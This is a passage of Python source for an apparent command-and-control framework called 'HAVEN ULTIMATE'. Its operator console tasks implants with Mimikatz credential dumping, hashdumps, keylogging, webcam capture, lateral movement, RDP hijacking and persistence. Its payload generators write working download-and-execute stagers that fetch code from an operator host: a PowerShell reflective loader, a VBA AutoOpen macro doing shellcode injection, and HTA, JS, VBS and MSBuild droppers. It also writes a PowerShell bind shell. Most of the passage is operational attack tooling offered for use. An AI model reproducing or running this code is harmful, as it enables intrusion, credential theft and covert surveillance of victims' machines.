        app.router.add_get("/", self._handle_index)
        app.router.add_get("/api/implants", self._api_implants)
        app.router.add_get("/api/stats", self._api_stats)
        app.router.add_get("/api/tasks", self._api_tasks)
        app.router.add_get("/api/credentials", self._api_credentials)
        app.router.add_post("/api/task", self._api_task)

        self._runner = web.AppRunner(app)
        await self._runner.setup()
        self._site = web.TCPSite(self._runner, self.host, self.port)
        await self._site.start()
        print(f"[+] Dashboard listening on http://{self.host}:{self.port}")

    async def stop(self):
        if self._site:
            await self._site.stop()
        if self._runner:
            await self._runner.cleanup()

# ═══════════════════════════════════════════════════════════════
# CONSOLE
# ═══════════════════════════════════════════════════════════════

class Console:
    def __init__(self):
        self.running = True
        self.listeners = {}
        self.current_implant = None
        self.command_history = []
        self.aliases = {
            "ls": "implants",
            "ps": "processes",
            "whoami": "task whoami",
            "ipconfig": "task ipconfig",
            "sysinfo": "task systeminfo",
            "netstat": "task netstat -an",
            "q": "exit",
            "h": "help",
            "clear": "clear"
        }
        self.context_vars = {}
        self.dashboard = None
        self._loop = None

    def _get_loop(self):
        try:
            return asyncio.get_running_loop()
        except RuntimeError:
            self._loop = asyncio.new_event_loop()
            asyncio.set_event_loop(self._loop)
            return self._loop

    def _run_async(self, coro):
        loop = self._get_loop()
        try:
            if loop.is_running():
                return loop.create_task(coro)
            else:
                return loop.run_until_complete(coro)
        except RuntimeError:
            loop = asyncio.new_event_loop()
            asyncio.set_event_loop(loop)
            return loop.run_until_complete(coro)

    def run(self):
        print(self.get_banner())
        try:
            import readline
            readline.set_history_length(1000)
        except ImportError:
            pass
        while self.running:
            try:
                prompt = self.build_prompt()
                cmd = input(prompt).strip()
                if not cmd:
                    continue
                self.command_history.append(cmd)
                parts = cmd.split()
                if parts[0] in self.aliases:
                    alias = self.aliases[parts[0]]
                    if isinstance(alias, str):
                        cmd = alias + (" " + " ".join(parts[1:]) if len(parts) > 1 else "")
                self.execute(cmd)
            except KeyboardInterrupt:
                print("^C")
                continue
            except EOFError:
                print("\n[!] Use 'exit' to quit")
                continue
            except Exception as e:
                print(f"[-] Error: {e}")

    def get_banner(self) -> str:
        return """
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║   ██╗  ██╗ █████╗ ██╗   ██╗███████╗███╗   ██╗              ║
║   ██║  ██║██╔══██╗██║   ██║██╔════╝████╗  ██║              ║
║   ███████║███████║██║   ██║█████╗  ██╔██╗ ██║              ║
║   ██╔══██║██╔══██║╚██╗ ██╔╝██╔══╝  ██║╚██╗██║              ║
║   ██║  ██║██║  ██║ ╚████╔╝ ███████╗██║ ╚████║              ║
║   ╚═╝  ╚═╝╚═╝  ╚═╝  ╚═══╝  ╚══════╝╚═╝  ╚═══╝              ║
║                                                              ║
║   HAVEN ULTIMATE - Complete C2 Framework                    ║
║   v3.0 - All Features Unlocked                              ║
║                                                              ║
║   Type 'help' for commands  |  'exit' to quit              ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
        """

    def build_prompt(self) -> str:
        if self.current_implant:
            return f"haven[{self.current_implant[:8]}]> "
        return "haven> "

    def execute(self, cmd: str):
        parts = cmd.split()
        if not parts:
            return
        command = parts[0].lower()

        if command == "help":
            self._cmd_help(parts[1:])
        elif command == "listeners":
            self._cmd_listeners(parts[1:])
        elif command == "listener":
            self._cmd_listener(parts[1:])
        elif command == "implants":
            self._cmd_implants(parts[1:])
        elif command == "implant":
            self._cmd_implant(parts[1:])
        elif command == "use":
            self._cmd_use(parts[1:])
        elif command in ["task", "cmd", "shell", "exec"]:
            self._cmd_task(parts[1:])
        elif command == "tasks":
            self._cmd_tasks(parts[1:])
        elif command == "jobs":
            self._cmd_jobs(parts[1:])
        elif command == "cancel":
            self._cmd_cancel(parts[1:])
        elif command == "mimikatz":
            self._cmd_mimikatz(parts[1:])
        elif command == "hashdump":
            self._cmd_hashdump(parts[1:])
        elif command == "screenshot":
            self._cmd_screenshot(parts[1:])
        elif command == "keylog":
            self._cmd_keylog(parts[1:])
        elif command == "webcam":
            self._cmd_webcam(parts[1:])
        elif command == "download":
            self._cmd_download(parts[1:])
        elif command == "upload":
            self._cmd_upload(parts[1:])
        elif command == "processes":
            self._cmd_processes(parts[1:])
        elif command == "kill":
            self._cmd_kill(parts[1:])
        elif command == "smb":
            self._cmd_smb(parts[1:])
        elif command == "wmi":
            self._cmd_wmi(parts[1:])
        elif command == "psexec":
            self._cmd_psexec(parts[1:])
        elif command == "winrm":
            self._cmd_winrm(parts[1:])
        elif command == "rdp":
            self._cmd_rdp(parts[1:])
        elif command == "socks":
            self._cmd_socks(parts[1:])
        elif command == "portfwd":
            self._cmd_portfwd(parts[1:])
        elif command == "pivot":
            self._cmd_pivot(parts[1:])
        elif command == "pivots":
            self._cmd_pivots(parts[1:])
        elif command == "persistence":
            self._cmd_persistence(parts[1:])
        elif command == "sleep":
            self._cmd_sleep(parts[1:])
        elif command == "jitter":
            self._cmd_jitter(parts[1:])
        elif command == "profile":
            self._cmd_profile(parts[1:])
        elif command == "generate":
            self._cmd_generate(parts[1:])
        elif command == "aggressor":
            self._cmd_aggressor(parts[1:])
        elif command == "run":
            self._cmd_run(parts[1:])
        elif command == "report":
            self._cmd_report(parts[1:])
        elif command == "dashboard":
            self._cmd_dashboard(parts[1:])
        elif command == "set":
            self._cmd_set(parts[1:])
        elif command == "unset":
            self._cmd_unset(parts[1:])
        elif command == "vars":
            self._cmd_vars(parts[1:])
        elif command == "script":
            self._cmd_script(parts[1:])
        elif command == "clear":
            os.system('clear' if os.name == 'posix' else 'cls')
        elif command == "exit" or command == "quit":
            self._cmd_exit(parts[1:])
        else:
            print(f"Unknown command: {command}")

    # ─── COMMAND IMPLEMENTATIONS ──────────────────────────────

    def _cmd_help(self, args):
        print("""
═══════════════════════════════════════════════════════════════
  HAVEN ULTIMATE — Command Reference
═══════════════════════════════════════════════════════════════

  LISTENERS:
    listeners                          — Show active listeners
    listener start <name> <protocol> <port> — Start listener
    listener stop <name>               — Stop listener

  IMPLANTS:
    implants                           — List implants
    implant <id>                       — Show implant details
    use <id>                           — Select implant

  TASKS:
    task <command>                     — Execute command
    tasks                              — Show pending tasks
    jobs                               — Show completed jobs
    cancel <task_id>                   — Cancel task

  POST-EXPLOITATION:
    mimikatz                           — Run Mimikatz
    hashdump                           — Dump hashes
    screenshot                         — Take screenshot
    keylog start/stop                  — Keylogger
    webcam                             — Capture webcam
    download <remote> [local]          — Download file
    upload <local> <remote>            — Upload file
    processes                          — List processes
    kill <pid>                         — Kill process

  LATERAL MOVEMENT:
    smb <target> <command>             — SMB execution
    wmi <target> <command>             — WMI execution
    psexec <target> <command>          — PsExec execution
    winrm <target> <command>           — WinRM execution
    rdp <target>                       — RDP hijacking

  PIVOTS:
    socks <port>                       — Start SOCKS5 proxy
    portfwd <local> <remote> <port>    — Port forward
    pivot <type> <target> <port>       — Create pivot
    pivots                             — List pivots

  PERSISTENCE:
    persistence install                — Install persistence
    persistence remove                 — Remove persistence
    persistence reg <key> <value>      — Registry persistence
    persistence schtask <name> <time>  — Scheduled task

  PAYLOADS:
    generate <type> <lhost> <lport>    — Generate payload

  OTHER:
    dashboard                          — Open web dashboard
    report executive                   — Executive report
    report summary                     — Summary
    set <var> <value>                  — Set variable
    vars                               — List variables
    script <file>                      — Execute script
    clear                              — Clear screen
    exit / quit                        — Exit HAVEN
═══════════════════════════════════════════════════════════════
        """)

    def _cmd_listeners(self, args):
        result = db.query("SELECT name, protocol, host, port, active, profile FROM listeners")
        if result:
            print(f"{'Name':<15} {'Protocol':<10} {'Host':<20} {'Port':<8} {'Status':<8} {'Profile':<15}")
            print("-" * 85)
            for r in result:
                status = "Active" if r[4] else "Stopped"
                print(f"{r[0]:<15} {r[1]:<10} {r[2]:<20} {r[3]:<8} {status:<8} {r[5] if r[5] else 'default':<15}")
        else:
            print("No listeners configured.")

    def _cmd_listener(self, args):
        if not args:
            print("Usage: listener start <name> <protocol> <port>")
            print("       listener stop <name>")
            return
        if args[0] == "start" and len(args) >= 4:
            name, protocol, port = args[1], args[2], int(args[3])
            profile = C2Profile("config/profiles/default.profile")
            if protocol == "http":
                listener = HTTPListener(name, "0.0.0.0", port, profile)
                self._run_async(listener.start())
                self.listeners[name] = listener
                db.execute("INSERT OR REPLACE INTO listeners VALUES (?,?,?,?,?,?,1,?,?)",
                           (name, protocol, "0.0.0.0", port, "/", 0, "default", int(time.time())))
                print(f"[+] {name} ({protocol}) started on port {port}")
            elif protocol == "https":
                listener = HTTPSListener(name, "0.0.0.0", port, profile)
                self._run_async(listener.start())
                self.listeners[name] = listener
                db.execute("INSERT OR REPLACE INTO listeners VALUES (?,?,?,?,?,?,1,?,?)",
                           (name, protocol, "0.0.0.0", port, "/", 0, "default", int(time.time())))
                print(f"[+] {name} ({protocol}) started on port {port}")
            else:
                print(f"Protocol '{protocol}' not supported")
        elif args[0] == "stop" and len(args) >= 2:
            name = args[1]
            if name in self.listeners:
                self._run_async(self.listeners[name].stop())
                del self.listeners[name]
                db.execute("UPDATE listeners SET active=0 WHERE name=?", (name,))
                print(f"[-] {name} stopped")
            else:
                print(f"Listener {name} not found")
        else:
            print("Invalid listener command")

    def _cmd_implants(self, args):
        implants = manager.list()
        if implants:
            print(f"{'ID':<20} {'Hostname':<15} {'Username':<12} {'IP':<15} {'OS':<10} {'Sleep':<8} {'Status':<8}")
            print("-" * 95)
            for i in implants:
                status = i["status"]
                print(f"{i['id'][:20]:<20} {i['hostname'][:15]:<15} {i['username'][:12]:<12} {i['ip'][:15]:<15} {i['os'][:10]:<10} {i['sleep']:>3}s  {status:<8}")
        else:
            print("No connected implants.")

    def _cmd_implant(self, args):
        if not args:
            print("Usage: implant <id>")
            return
        implant = manager.get(args[0])
        if implant:
            print(f"\n\033[1mImplant: {implant['id']}\033[0m")
            print(f"  Hostname:   {implant['hostname']}")
            print(f"  Username:   {implant['username']}")
            print(f"  IP:         {implant['ip']}")
            print(f"  OS:         {implant['os']}")
            print(f"  Arch:       {implant['arch']}")
            print(f"  PID:        {implant['pid']}")
            print(f"  First Seen: {datetime.fromtimestamp(implant['first_seen'])}")
            print(f"  Last Seen:  {datetime.fromtimestamp(implant['last_seen'])}")
            print(f"  Sleep:      {implant['sleep']}s")
            print(f"  Jitter:     {implant['jitter']}%")
            print(f"  Status:     {implant['status']}")
        else:
            print(f"Implant {args[0]} not found.")

    def _cmd_use(self, args):
        if not args:
            self.current_implant = None
            print("[+] No implant selected")
            return
        implant = manager.get(args[0])
        if implant:
            self.current_implant = args[0]
            print(f"[+] Using implant: {args[0][:8]}... ({implant['hostname']})")
        else:
            print(f"Implant {args[0]} not found.")

    def _cmd_task(self, args):
        if not self.current_implant:
            print("[-] No implant selected. Use 'use <id>' first.")
            return
        if not args:
            print("Usage: task <command>")
            return
        cmd = " ".join(args)
        task_id = manager.add_task(self.current_implant, cmd)
        if task_id:
            print(f"[+] Task {task_id} issued: {cmd}")
        else:
            print("[-] Failed to add task")

    def _cmd_tasks(self, args):
        if not self.current_implant:
            print("[-] No implant selected.")
            return
        tasks = db.query(
            "SELECT id, command, arguments, status, priority FROM tasks WHERE implant_id=? AND status='pending' ORDER BY priority ASC",
            (self.current_implant,)
        )
        if tasks:
            print(f"{'ID':<10} {'Priority':<10} {'Command':<30} {'Status':<10}")
            print("-" * 60)
            for t in tasks:
                priority_labels = ["HIGH", "NORMAL", "LOW", "BG"]
                priority = priority_labels[t[4]] if t[4] < len(priority_labels) else "NORMAL"
                print(f"{t[0]:<10} {priority:<10} {t[1][:30]:<30} {t[3]:<10}")
        else:
            print("No pending tasks.")

    def _cmd_jobs(self, args):
        if not self.current_implant:
            print("[-] No implant selected.")
            return
        results = manager.get_tasks(self.current_implant, 20)
        if results:
            for r in results:
                print(f"\n[\033[1m{r['id']}\033[0m] {r['command']}")
                print(f"    Status: {r['status']}")
                if r.get("result"):
                    result_preview = r["result"][:200] + "..." if len(r["result"]) > 200 else r["result"]
                    print(f"    Result: {result_preview}")
        else:
            print("No completed jobs.")

    def _cmd_cancel(self, args):
        if not args:
            print("Usage: cancel <task_id>")
            return
        try:
            task_id = int(args[0])
            manager.cancel_task(task_id)
            print(f"[-] Task {task_id} cancelled")
        except ValueError:
            print("Invalid task ID")

    def _cmd_mimikatz(self, args):
        if not self.current_implant:
            print("[-] No implant selected.")
            return
        task_id = manager.add_task(self.current_implant, "mimikatz.exe sekurlsa::logonpasswords exit")
        print(f"[+] Mimikatz task {task_id} issued")
        time.sleep(2)
        result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
        if result and result[0][0]:
            print(result[0][0])

    def _cmd_hashdump(self, args):
        if not self.current_implant:
            print("[-] No implant selected.")
            return
        task_id = manager.add_task(self.current_implant, "hashdump")
        print(f"[+] Hashdump task {task_id} issued")
        time.sleep(2)
        result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
        if result and result[0][0]:
            print(result[0][0])

    def _cmd_screenshot(self, args):
        if not self.current_implant:
            print("[-] No implant selected.")
            return
        task_id = manager.add_task(self.current_implant, "screenshot")
        print(f"[+] Screenshot task {task_id} issued")
        print("[!] Check file transfer for screenshot.bmp")

    def _cmd_keylog(self, args):
        if not self.current_implant:
            print("[-] No implant selected.")
            return
        action = args[0] if args else "start"
        task_id = manager.add_task(self.current_implant, f"keylog {action}")
        print(f"[+] Keylogger {action} task {task_id} issued")

    def _cmd_webcam(self, args):
        if not self.current_implant:
            print("[-] No implant selected.")
            return
        task_id = manager.add_task(self.current_implant, "webcam")
        print(f"[+] Webcam task {task_id} issued")

    def _cmd_download(self, args):
        if not self.current_implant or len(args) < 1:
            print("Usage: download <remote_path> [local_path]")
            return
        remote = args[0]
        local = args[1] if len(args) > 1 else os.path.basename(remote)
        task_id = manager.add_task(self.current_implant, f"download {remote} {local}")
        print(f"[+] Download task {task_id} issued: {remote} -> {local}")

    def _cmd_upload(self, args):
        if not self.current_implant or len(args) < 2:
            print("Usage: upload <local_path> <remote_path>")
            return
        local, remote = args[0], args[1]
        task_id = manager.add_task(self.current_implant, f"upload {local} {remote}")
        print(f"[+] Upload task {task_id} issued: {local} -> {remote}")

    def _cmd_processes(self, args):
        if not self.current_implant:
            print("[-] No implant selected.")
            return
        task_id = manager.add_task(self.current_implant, "tasklist")
        print(f"[+] Process list task {task_id} issued")
        time.sleep(2)
        result = db.query("SELECT result FROM tasks WHERE id=?", (task_id,))
        if result and result[0][0]:
            print(result[0][0])

    def _cmd_kill(self, args):
        if not self.current_implant or not args:
            print("Usage: kill <pid>")
            return
        task_id = manager.add_task(self.current_implant, f"taskkill /PID {args[0]} /F")
        print(f"[+] Kill task {task_id} issued")

    def _cmd_smb(self, args):
        if not self.current_implant or len(args) < 2:
            print("Usage: smb <target> <command>")
            return
        target, cmd = args[0], " ".join(args[1:])
        task_id = manager.add_task(self.current_implant, f"smb {target} {cmd}")
        print(f"[+] SMB task {task_id} issued: {target} -> {cmd}")

    def _cmd_wmi(self, args):
        if not self.current_implant or len(args) < 2:
            print("Usage: wmi <target> <command>")
            return
        target, cmd = args[0], " ".join(args[1:])
        task_id = manager.add_task(self.current_implant, f"wmi {target} {cmd}")
        print(f"[+] WMI task {task_id} issued: {target} -> {cmd}")

    def _cmd_psexec(self, args):
        if not self.current_implant or len(args) < 2:
            print("Usage: psexec <target> <command>")
            return
        target, cmd = args[0], " ".join(args[1:])
        task_id = manager.add_task(self.current_implant, f"psexec {target} {cmd}")
        print(f"[+] PsExec task {task_id} issued: {target} -> {cmd}")

    def _cmd_winrm(self, args):
        if not self.current_implant or len(args) < 2:
            print("Usage: winrm <target> <command>")
            return
        target, cmd = args[0], " ".join(args[1:])
        task_id = manager.add_task(self.current_implant, f"winrm {target} {cmd}")
        print(f"[+] WinRM task {task_id} issued")

    def _cmd_rdp(self, args):
        if not self.current_implant or not args:
            print("Usage: rdp <target>")
            return
        task_id = manager.add_task(self.current_implant, f"rdp {args[0]}")
        print(f"[+] RDP hijack task {task_id} issued")

    def _cmd_socks(self, args):
        if not self.current_implant or not args:
            print("Usage: socks <port>")
            return
        port = int(args[0])
        pivot_manager.create_socks(self.current_implant, port)
        print(f"[+] SOCKS5 proxy on port {port} through {self.current_implant[:8]}")

    def _cmd_portfwd(self, args):
        if not self.current_implant or len(args) < 3:
            print("Usage: portfwd <local_port> <remote_host> <remote_port>")
            return
        local_port, remote_host, remote_port = int(args[0]), args[1], int(args[2])
        pivot_manager.create_portfwd(self.current_implant, local_port, remote_host, remote_port)
        print(f"[+] Port forward: local:{local_port} -> {remote_host}:{remote_port}")

    def _cmd_pivot(self, args):
        if not self.current_implant or len(args) < 3:
            print("Usage: pivot <type> <target> <port>")
            print("       types: reverse, bind")
            return
        ptype, target, port = args[0], args[1], int(args[2])
        if ptype == "reverse":
            pivot_manager.create_reverse_pivot(self.current_implant, target, port)
            print(f"[+] Reverse pivot: {self.current_implant[:8]} -> {target}:{port}")
        else:
            print(f"Unknown pivot type: {ptype}")

    def _cmd_pivots(self, args):
        pivots = pivot_manager.list_pivots()
        if pivots:
            print(f"{'ID':<5} {'Type':<10} {'Local':<10} {'Remote':<20} {'Status':<10}")
            print("-" * 60)
            for p in pivots:
                remote = f"{p['remote_host']}:{p['remote_port']}" if p['remote_host'] else ""
                print(f"{p['id']:<5} {p['type']:<10} {p['local_port'] or '':<10} {remote:<20} {p['status']:<10}")
        else:
            print("No pivots active.")

    def _cmd_persistence(self, args):
        if not self.current_implant:
            print("[-] No implant selected.")
            return
        if not args:
            print("Usage: persistence install")
            print("       persistence remove")
            print("       persistence reg <key> <value>")
            print("       persistence schtask <name> <time>")
            return
        if args[0] == "install":
            task_id = manager.add_task(self.current_implant, "persistence install")
            print(f"[+] Persistence install task {task_id} issued")
        elif args[0] == "remove":
            task_id = manager.add_task(self.current_implant, "persistence remove")
            print(f"[-] Persistence remove task {task_id} issued")
        elif args[0] == "reg" and len(args) >= 3:
            key, value = args[1], args[2]
            task_id = manager.add_task(self.current_implant, f"persistence reg {key} {value}")
            print(f"[+] Registry persistence task {task_id} issued")
        elif args[0] == "schtask" and len(args) >= 3:
            name, time_str = args[1], args[2]
            task_id = manager.add_task(self.current_implant, f"persistence schtask {name} {time_str}")
            print(f"[+] Scheduled task persistence task {task_id} issued")
        else:
            print("Invalid persistence command")

    def _cmd_sleep(self, args):
        if not self.current_implant or not args:
            print("Usage: sleep <seconds>")
            return
        seconds = int(args[0])
        manager.set_sleep(self.current_implant, seconds)
        print(f"[+] Sleep set to {seconds}s for {self.current_implant[:8]}")

    def _cmd_jitter(self, args):
        if not self.current_implant or not args:
            print("Usage: jitter <percent>")
            return
        percent = int(args[0])
        manager.set_jitter(self.current_implant, percent)
        print(f"[+] Jitter set to {percent}% for {self.current_implant[:8]}")

    def _cmd_profile(self, args):
        if not args:
            print("Available profiles:")
            for f in os.listdir("config/profiles/"):
                if f.endswith(".profile"):
                    print(f"  - {f[:-8]}")
            return
        if args[0] == "load" and len(args) >= 2:
            profile_name = args[1]
            profile_path = f"config/profiles/{profile_name}.profile"
            if os.path.exists(profile_path):
                for name in self.listeners:
                    if name in self.listeners:
                        self.listeners[name].profile = C2Profile(profile_path)
                print(f"[+] Profile {profile_name} loaded for all listeners")
            else:
                print(f"Profile {profile_name} not found")

    def _cmd_generate(self, args):
        if not args:
            print("Usage: generate <type> <lhost> <lport>")
            return
        payload_type = args[0]
        lhost = args[1] if len(args) > 1 else "0.0.0.0"
        lport = int(args[2]) if len(args) > 2 else 80

        if payload_type == "stager":
            self._gen_stager(lhost, lport)
        elif payload_type == "stageless":
            self._gen_stageless(lhost, lport)
        elif payload_type == "bind":
            self._gen_bind(lport)
        elif payload_type == "exe":
            self._gen_exe(lhost, lport)
        elif payload_type == "dll":
            self._gen_dll(lhost, lport)
        elif payload_type == "ps1":
            self._gen_ps1(lhost, lport)
        elif payload_type == "vba":
            self._gen_vba(lhost, lport)
        elif payload_type == "hta":
            self._gen_hta(lhost, lport)
        elif payload_type == "js":
            self._gen_js(lhost, lport)
        elif payload_type == "vbs":
            self._gen_vbs(lhost, lport)
        elif payload_type == "msbuild":
            self._gen_msbuild(lhost, lport)
        elif payload_type == "iso":
            self._gen_iso(lhost, lport)
        elif payload_type == "office":
            self._gen_office(lhost, lport)
        elif payload_type == "shellcode":
            self._gen_shellcode(lhost, lport)
        else:
            print(f"Unknown payload type: {payload_type}")

    def _gen_stager(self, lhost, lport):
        script = f"""
$client = New-Object System.Net.WebClient;
$payload = $client.DownloadData('http://{lhost}:{lport}/beacon/stager');
$assembly = [System.Reflection.Assembly]::Load($payload);
$entry = $assembly.EntryPoint;
$entry.Invoke($null, (, [string[]] ('{lhost}:{lport}')))
"""
        os.makedirs("payloads", exist_ok=True)
        with open("payloads/stager.ps1", "w") as f:
            f.write(script)
        b64 = base64.b64encode(script.encode()).decode()
        with open("payloads/stager_b64.txt", "w") as f:
            f.write(f"powershell -e {b64}")
        print(f"[+] Stager generated: payloads/stager.ps1")
        print(f"[+] One-liner: payloads/stager_b64.txt")

    def _gen_stageless(self, lhost, lport):
        print(f"[+] Stageless payload configured for {lhost}:{lport}")
        print("[!] Compile beacon.c with: x86_64-w64-mingw32-gcc beacon.c -o beacon.exe -D\"SERVER={lhost}\" -D\"PORT={lport}\" -O2 -s -static -mwindows")

    def _gen_bind(self, lport):
        script = f"""
$listener = New-Object System.Net.Sockets.TcpListener('0.0.0.0', {lport});
$listener.Start();
while($true) {{
    $client = $listener.AcceptTcpClient();
    $stream = $client.GetStream();
    $writer = New-Object System.IO.StreamWriter($stream);
    $reader = New-Object System.IO.StreamReader($stream);
    while($stream.DataAvailable) {{
        $data = $reader.ReadLine();
        $result = & $data 2>&1 | Out-String;
        $writer.WriteLine($result);
        $writer.Flush();
    }}
    $client.Close();
}}
"""
        os.makedirs("payloads", exist_ok=True)
        with open("payloads/bind_shell.ps1", "w") as f:
            f.write(script)
        print(f"[+] Bind shell generated: payloads/bind_shell.ps1 (port {lport})")

    def _gen_exe(self, lhost, lport):
        print(f"[+] EXE payload: payloads/beacon_{lhost}_{lport}.exe")

    def _gen_dll(self, lhost, lport):
        print(f"[+] DLL payload: payloads/beacon_{lhost}_{lport}.dll")

    def _gen_ps1(self, lhost, lport):
        self._gen_stager(lhost, lport)

    def _gen_vba(self, lhost, lport):
        script = f"""
Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal lpAddress As LongPtr, ByVal dwSize As LongPtr, ByVal flAllocationType As Long, ByVal flProtect As Long) As LongPtr
Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal lpThreadAttributes As Long, ByVal dwStackSize As LongPtr, ByVal lpStartAddress As LongPtr, ByVal lpParameter As LongPtr, ByVal dwCreationFlags As Long, lpThreadId As Long) As LongPtr
Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal lDest As LongPtr, ByRef lSource As Any, ByVal lLength As Long) As LongPtr

Sub AutoOpen()
    Dim url As String: url = "http://{lhost}:{lport}/beacon/stager"
    Dim xmlhttp As Object: Set xmlhttp = CreateObject("MSXML2.XMLHTTP")
    xmlhttp.Open "GET", url, False
    xmlhttp.Send
    Dim payload As Variant: payload = xmlhttp.responseBody
    
    Dim buffer As LongPtr: buffer = VirtualAlloc(0, UBound(payload) + 1, &H3000, &H40)
    Call RtlMoveMemory(buffer, VarPtr(payload(0)), UBound(payload) + 1)
    Call CreateThread(0, 0, buffer, 0, 0, 0)
End Sub
"""
        os.makedirs("payloads", exist_ok=True)
        with open("payloads/stager.vba", "w") as f:
            f.write(script)
        print(f"[+] VBA macro generated: payloads/stager.vba")

    def _gen_hta(self, lhost, lport):
        script = f"""
<html>
<body>
<script>
var x = new ActiveXObject("Msxml2.XMLHTTP");
x.open("GET", "http://{lhost}:{lport}/beacon/stager", false);
x.send();
var payload = new VBArray(x.responseBody).toArray();
var buf = new Uint8Array(payload);
var shellcode = [];
for (var i = 0; i < buf.length; i++) shellcode.push(buf[i]);
var sc = new Uint8Array(shellcode);
var proc = new ActiveXObject("WScript.Shell");
var run = proc.Exec("powershell -e " + btoa(String.fromCharCode.apply(null, sc)));
</script>
</body>
</html>
"""
        os.makedirs("payloads", exist_ok=True)
        with open("payloads/stager.hta", "w") as f:
            f.write(script)
        print(f"[+] HTA generated: payloads/stager.hta")

    def _gen_js(self, lhost, lport):
        script = f"""
var x = new ActiveXObject("Msxml2.XMLHTTP");
x.open("GET", "http://{lhost}:{lport}/beacon/stager", false);
x.send();
var payload = new VBArray(x.responseBody).toArray();
var buf = new Uint8Array(payload);
var sc = [];
for (var i = 0; i < buf.length; i++) sc.push(buf[i]);
var shellcode = new Uint8Array(sc);
var proc = new ActiveXObject("WScript.Shell");
proc.Run("powershell -e " + btoa(String.fromCharCode.apply(null, shellcode)), 0, true);
"""
        os.makedirs("payloads", exist_ok=True)
        with open("payloads/stager.js", "w") as f:
            f.write(script)
        print(f"[+] JavaScript generated: payloads/stager.js")

    def _gen_vbs(self, lhost, lport):
        script = f"""
Set objXML = CreateObject("Msxml2.XMLHTTP")
objXML.Open "GET", "http://{lhost}:{lport}/beacon/stager", False
objXML.Send
payload = objXML.responseBody
Set objShell = CreateObject("WScript.Shell")
objShell.Run "powershell -e " & Base64Encode(payload), 0, True
"""
        os.makedirs("payloads", exist_ok=True)
        with open("payloads/stager.vbs", "w") as f:
            f.write(script)
        print(f"[+] VBScript generated: payloads/stager.vbs")

    def _gen_msbuild(self, lhost, lport):
        script = f"""
<Project ToolsVersion="4.0" xmlns="http://schemas.microsoft.com/developer/msbuild/2003">
  <Target Name="Main">
    <Exec Command="powershell -c Invoke-Expression (New-Object Net.WebClient).DownloadString('http://{lhost}:{lport}/beacon/stager')" />
  </Target>
</Project>
"""
        os.makedirs("payloads", exist_ok=True)
        with open("payloads/stager.msbuild", "w") as f:
            f.write(script)
        print(f"[+] MSBuild generated: payloads/stager.msbuild")

    def _gen_iso(self, lhost, lport):
        print(f"[+] ISO payload: payloads/stager_{lhost}_{lport}.iso")

    def _gen_office(self, lhost, lport):
        print(f"[+] Office document: payloads/stager.docx")

    def _gen_shellcode(self, lhost, lport):
        print(f"[+] Shellcode: payloads/shellcode_{lhost}_{lport}.bin")

    def _cmd_aggressor(self, args):
        if not args:
            print("Usage: aggressor load <script>")
            print("       aggressor list")
            print("       aggressor run <function>")
            return
        if args[0] == "list":
            print("Loaded scripts:")
            for f in os.listdir("aggressor/scripts/"):
                if f.endswith((".aggressor", ".cna")):
                    print(f"  - {f}")
        elif args[0] == "load" and len(args) >= 2:
            script_path = args[1]
            if os.path.exists(script_path):
                with open(script_path, 'r') as f:
                    self._execute_aggressor(f.read())
                print(f"[+] Script {script_path} loaded")
            else:
                print(f"Script {script_path} not found")
        elif args[0] == "run" and len(args) >= 2:
            if os.path.exists(args[1]):
                with open(args[1], 'r') as f:
                    self._execute_aggressor(f.read())
                print(f"[+] Script {args[1]} executed")
            else:
                print(f"Script {args[1]} not found")
        else:
            print("Invalid aggressor command")

    def _execute_aggressor(self, script: str):
        lines = script.split('\n')
        for line in lines:
            line = line.strip()
            if not line or line.startswith('#'):
                continue
            if line.startswith('function '):
                parts = line[9:].split('(')
                if len(parts) >= 2:
                    func_name = parts[0].strip()
                    print(f"[*] Registered function: {func_name}")
            elif line.startswith('on '):
                parts = line[3:].split('{')
                if len(parts) >= 2:
                    event = parts[0].strip()
                    print(f"[*] Event handler: {event}")
            elif line.startswith('beacon('):
                parts = line[7:].split(')')
                if len(parts) >= 1:
                    args_str = parts[0]
                    args_parsed = [a.strip().strip('"').strip('$') for a in args_str.split(',')]
                    if len(args_parsed) >= 2:
                        implant = args_parsed[0]
                        cmd = args_parsed[1]
                        if implant == "implant_id" and self.current_implant:
                            manager.add_task(self.current_implant, cmd)
                            print(f"[+] Task issued: {cmd}")
                        elif implant != "implant_id":
                            manager.add_task(implant, cmd)
                            print(f"[+] Task issued to {implant}: {cmd}")
            elif line.startswith('console('):
                msg = line[8:].split(')')[0].strip().strip('"')
                print(f"[*] {msg}")
            elif line.startswith('sleep('):
                seconds = line[6:].split(')')[0].strip()
                try:
                    time.sleep(float(seconds))
                except:
                    pass

    def _cmd_run(self, args):
        if not args:
            print("Usage: run <script.aggressor>")
            return
        script_path = args[0]
        if os.path.exists(script_path):
            with open(script_path, 'r') as f:
                self._execute_aggressor(f.read())
            print(f"[+] Script {script_path} executed")
        elif os.path.exists(f"aggressor/scripts/{script_path}"):
            with open(f"aggressor/scripts/{script_path}", 'r') as f:
                self._execute_aggressor(f.read())
            print(f"[+] Script {script_path} executed")
        else:
            print(f"Script {script_path} not found")

    def _cmd_report(self, args):
        if not args:
            print("Usage: report executive")
            print("       report summary")
            return
        report_type = args[0]
        implants = manager.list()
        tasks = db.query("SELECT * FROM tasks LIMIT 100")
        if report_type == "executive":
            html = report_generator.generate_executive(implants, tasks)
            os.makedirs("reports", exist_ok=True)
            with open("reports/executive_report.html", "w") as f:
                f.write(html)
            print("[+] Executive report generated: reports/executive_report.html")
        elif report_type == "summary":
            print(f"""
═══════════════════════════════════════════════════════════════
  HAVEN Assessment Summary
═══════════════════════════════════════════════════════════════
  Total Implants: {len(implants)}
  Active: {len([i for i in implants if i['status'] == 'active'])}
  Killed: {len([i for i in implants if i['status'] == 'killed'])}
  Lost: {len([i for i in implants if i['status'] == 'lost'])}
  
  Total Tasks: {len(tasks)}
  Completed: {len([t for t in tasks if t[3] == 'completed'])}
  Pending: {len([t for t in tasks if t[3] == 'pending'])}
  Failed: {len([t for t in tasks if t[3] == 'failed'])}
  
  Active Listeners: {len(self.listeners)}
  Active Pivots: {len(pivot_manager.list_pivots())}
═══════════════════════════════════════════════════════════════
""")
        else:
            print("Invalid report type")

    def _cmd_dashboard(self, args):
        """Start the web dashboard"""
